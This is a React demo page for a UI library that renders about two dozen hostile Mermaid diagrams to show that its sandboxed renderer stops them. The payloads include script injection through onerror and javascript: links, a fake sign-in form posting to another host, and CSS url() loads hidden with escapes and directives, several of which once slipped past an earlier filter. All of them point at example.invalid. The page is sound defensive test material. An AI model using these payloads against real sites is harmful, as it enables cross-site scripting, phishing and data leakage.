'use client';

import { MermaidDiagram } from '@ship-it-ui/markdown/mermaid';
import { Button, Heading, StatusRegion } from '@ship-it-ui/ui';
import { useState } from 'react';

/**
 * Text you do not trust: one diagram per known route out, each drawn in the sandboxed frame, where
 * the browser blocks every request its text makes; an image shape is not drawn at all. Each script
 * tries to set `window.__mermaidProbe`; each address points at `example.invalid`, which never
 * resolves, so a request to it would show in the browser's network tab. None succeeds.
 */
const ATTACKS: { title: string; tries: string; chart: string }[] = [
  {
    title: 'An image with an error handler in a label',
    tries: 'Tries to run a script from an image that fails to load.',
    chart: ['flowchart TD', `  A["<img src=x onerror='window.__mermaidProbe=1'>"]`].join('\n'),
  },
  {
    title: 'A script in a label',
    tries: 'Tries to run a script element written in a label.',
    chart: ['flowchart TD', '  A["<script>window.__mermaidProbe=1</script>"]'].join('\n'),
  },
  {
    title: 'A javascript: link',
    tries: 'Tries to run a script when the node is clicked.',
    chart: [
      'flowchart TD',
      '  A[Docs]',
      '  click A href "javascript:window.__mermaidProbe=1"',
    ].join('\n'),
  },
  {
    title: 'A link to another site',
    tries: 'Tries to make the node a link that opens another site in a new tab.',
    chart: [
      'flowchart TD',
      '  A[Docs]',
      '  click A href "https://example.invalid/docs" _blank',
    ].join('\n'),
  },
  {
    title: 'Loose security from front matter',
    tries: 'Tries to turn the security level down and HTML labels on, then run an error handler.',
    chart: [
      '---',
      'config:',
      '  securityLevel: loose',
      '  htmlLabels: true',
      '---',
      'flowchart TD',
      `  A["<img src=x onerror='window.__mermaidProbe=1'>"]`,
    ].join('\n'),
  },
  {
    title: 'CSS from front matter',
    tries:
      'Tries to load an image through the theme CSS. The setting is ignored, and the diagram is drawn in the sandbox.',
    chart: [
      '---',
      'config:',
      '  themeCSS: ".node rect { fill: url(https://example.invalid/theme-css.png) }"',
      '---',
      'flowchart TD',
      '  A[Styled] --> B[Node]',
    ].join('\n'),
  },
  {
    title: 'CSS in the font setting',
    tries:
      'Tries to load an image by closing the font declaration early. The setting is ignored, and the diagram is drawn in the sandbox.',
    chart: [
      '---',
      'config:',
      '  fontFamily: "x; background-image: url(https://example.invalid/font-family.png)"',
      '---',
      'flowchart TD',
      '  A[Font] --> B[Family]',
    ].join('\n'),
  },
  {
    title: 'An inline style in a label',
    tries:
      'Tries to load a background image from a style attribute. The attribute is removed, and the diagram is drawn in the sandbox.',
    chart: [
      'flowchart TD',
      `  A["<span style='background:url(https://example.invalid/inline-style.png)'>styled</span>"]`,
    ].join('\n'),
  },
  {
    title: 'A sign-in form in a label',
    tries: 'Tries to show a password field that posts to another host.',
    chart: [
      'flowchart TD',
      `  A["<form action='https://example.invalid/post' method='post'><input name='pw' placeholder='Password'><button>Sign in</button></form>"]`,
    ].join('\n'),
  },
  {
    title: 'A video in a label',
    tries: 'Tries to load a poster image and a video from another host.',
    chart: [
      'flowchart TD',
      `  A["<video poster='https://example.invalid/poster.png' src='https://example.invalid/video.mp4'></video>"]`,
    ].join('\n'),
  },
  {
    title: 'An image button in a label',
    tries: 'Tries to load an image through an input of type image.',
    chart: [
      'flowchart TD',
      `  A["<input type='image' src='https://example.invalid/input-image.png'>"]`,
    ].join('\n'),
  },
  {
    title: 'A disclosure in a label',
    tries: 'Tries to put a focusable summary inside the hidden drawing.',
    chart: [
      'flowchart TD',
      '  A["<details open><summary>Open</summary>hidden text</details>"]',
    ].join('\n'),
  },
  {
    title: 'An id in a label',
    tries:
      'Tries to make a label element the page-level name window.__mermaidProbe through its id. The id is removed.',
    chart: ['flowchart TD', `  A["<span id='__mermaidProbe'>x</span>"]`].join('\n'),
  },
  {
    title: 'A style definition with url()',
    tries:
      'Tries to load an image through a state classDef, applied with class, while the diagram is drawn. It is drawn in the sandbox, where the browser blocks the request.',
    chart: [
      'stateDiagram-v2',
      '  [*] --> Still',
      '  classDef evil background-image:url(https://example.invalid/class-def.png)',
      '  class Still evil',
    ].join('\n'),
  },
  {
    title: 'A style definition applied with :::',
    tries:
      'Tries the same, with the class applied as Still:::evil. It is drawn in the sandbox, where the browser blocks the request.',
    chart: [
      'stateDiagram-v2',
      '  [*] --> Still:::evil',
      '  classDef evil background-image:url(https://example.invalid/class-def-colons.png)',
    ].join('\n'),
  },
  {
    title: 'A style definition with an escaped url',
    tries:
      'Tries the same with url spelled as the CSS escape \\75rl(, so the text holds no "url(". It is drawn in the sandbox, where the browser blocks the request.',
    chart: [
      'stateDiagram-v2',
      '  [*] --> Still',
      '  classDef evil background-image:\\75rl(https://example.invalid/class-def-escaped.png)',
      '  class Still evil',
    ].join('\n'),
  },
  {
    title: 'A style definition with image-set()',
    tries:
      'Tries to load an image through image-set(), which takes a plain string as an address. It is drawn in the sandbox, where the browser blocks the request.',
    chart: [
      'stateDiagram-v2',
      '  [*] --> Still',
      '  classDef evil background-image:image-set("https://example.invalid/class-def-image-set.png" 1x)',
      '  class Still evil',
    ].join('\n'),
  },
  {
    title: 'A block diagram style definition',
    tries:
      "Tries to load an image through a block diagram's classDef while it is drawn. It is drawn in the sandbox, where the browser blocks the request.",
    chart: [
      'block-beta',
      '  columns 1',
      '  A["Block"]',
      '  classDef evil background-image:url(https://example.invalid/block-class-def.png)',
      '  class A evil',
    ].join('\n'),
  },
  {
    title: 'A C4 element style with an escaped url',
    tries:
      "Tries to load an image through a C4 element's background colour, with url spelled as the escape \\75rl(. An earlier version of the text check let it through and the browser fetched it. It is drawn in the sandbox, where the browser blocks the request.",
    chart: [
      'C4Context',
      '  Person(a, "Alice")',
      '  System(b, "Sys")',
      '  Rel(a, b, "uses")',
      '  UpdateElementStyle(a, $bgColor="\\75rl(//example.invalid/c4-bg.svg#a)")',
    ].join('\n'),
  },
  {
    title: "A gantt chart's today marker with an escaped url",
    tries:
      "Tries to load an image through the style of a gantt chart's today marker, with url spelled as \\75rl(. It is drawn in the sandbox, where the browser blocks the request.",
    chart: [
      'gantt',
      '  dateFormat YYYY-MM-DD',
      '  todayMarker stroke:\\75rl(https://example.invalid/today-marker.svg#a)',
      '  section Build',
      '  Design :a1, 2026-01-01, 3d',
    ].join('\n'),
  },
  {
    title: 'An image shape',
    tries:
      'Tries to fetch an image while the diagram is drawn. The sandbox blocks the image and Mermaid then fails to draw the shape, so the diagram is not drawn and its source is shown.',
    chart: [
      'flowchart TD',
      '  A[Start] --> B@{ img: "https://example.invalid/image-shape.png", label: "Image" }',
    ].join('\n'),
  },
  {
    title: 'An image shape with an escaped key',
    tries:
      'Tries the same with the key spelled as an escape. It is not drawn either: the sandbox blocks the image.',
    chart: [
      'flowchart TD',
      '  A[Start] --> B@{ "\\x69mg": "https://example.invalid/image-shape-escaped.png", label: "Image" }',
    ].join('\n'),
  },
  {
    title: "A sequence diagram actor's icon",
    tries:
      'Tries to fetch an image as the icon of an actor while the diagram is drawn. An earlier version of the text check did not know the statement and the browser fetched it. It is drawn in the sandbox, where the browser blocks the request, and the actor is drawn without its icon.',
    chart: [
      'sequenceDiagram',
      '  participant Alice',
      '  properties Alice: {"icon": "https://example.invalid/actor-icon.png"}',
      '  Alice->>Alice: Hello',
    ].join('\n'),
  },
  {
    title: 'A style definition with a directive inside url',
    tries:
      'Tries to load an image through a classDef whose url has a directive written inside it. Mermaid deletes the directive before it draws, so an earlier version of the text check read no "url(" and the browser fetched it. It is drawn in the sandbox, where the browser blocks the request.',
    chart: [
      'stateDiagram-v2',
      '  [*] --> Still',
      '  classDef evil background-image:u%%{init: {}}%%rl(https://example.invalid/class-def-directive.png)',
      '  class Still evil',
    ].join('\n'),
  },
  {
    title: 'A per-diagram setting',
    tries:
      "Tries to load an image through a sankey diagram's link colour, set from front matter. The setting is ignored, and the diagram is drawn in the sandbox.",
    chart: [
      '---',
      'config:',
      '  sankey:',
      '    linkColor: "url(https://example.invalid/sankey-link.png)"',
      '---',
      'sankey',
      'A,B,10',
      'B,C,5',
    ].join('\n'),
  },
];

/** Not an attack: an ordinary diagram the first text check refused, and the sandbox draws. */
const ORDINARY = {
  title: 'An ordinary class diagram, drawn',
  tries:
    'Not an attack: a method named url(String). The first text check refused this diagram because its text holds url(. The sandbox draws it, as it draws any text; drawn in the page, the check lets it through too, because nothing after the parenthesis could name another host.',
  chart: [
    'classDiagram',
    '  class Link {',
    '    +url(String) String',
    '    +src() String',
    '  }',
  ].join('\n'),
};

declare global {
  interface Window {
    __mermaidProbe?: unknown;
  }
}

export default function Example() {
  const [probe, setProbe] = useState('');
  // A script payload sets a number; an element that took the name through its id is not a script.
  const check = () =>
    setProbe(
      typeof window.__mermaidProbe === 'number'
        ? 'The probe is set: a script ran.'
        : 'The probe is not set: no script ran.',
    );

  return (
    <div className="flex w-full flex-col gap-6">
      {[...ATTACKS, ORDINARY].map((attack) => (
        <section key={attack.title} className="flex flex-col gap-2">
          <Heading as="h3" className="text-title-sm text-text m-0 font-medium">
            {attack.title}
          </Heading>
          <p className="text-body-sm text-text-muted m-0">{attack.tries}</p>
          <MermaidDiagram chart={attack.chart} label={attack.title} />
        </section>
      ))}
      <div className="flex items-center gap-3">
        <Button onClick={check} className="focus-visible:outline-hidden">
          Check the probe
        </Button>
        <span className="text-body-sm text-text" aria-hidden="true">
          {probe}
        </span>
        <StatusRegion message={probe} />
      </div>
    </div>
  );
}
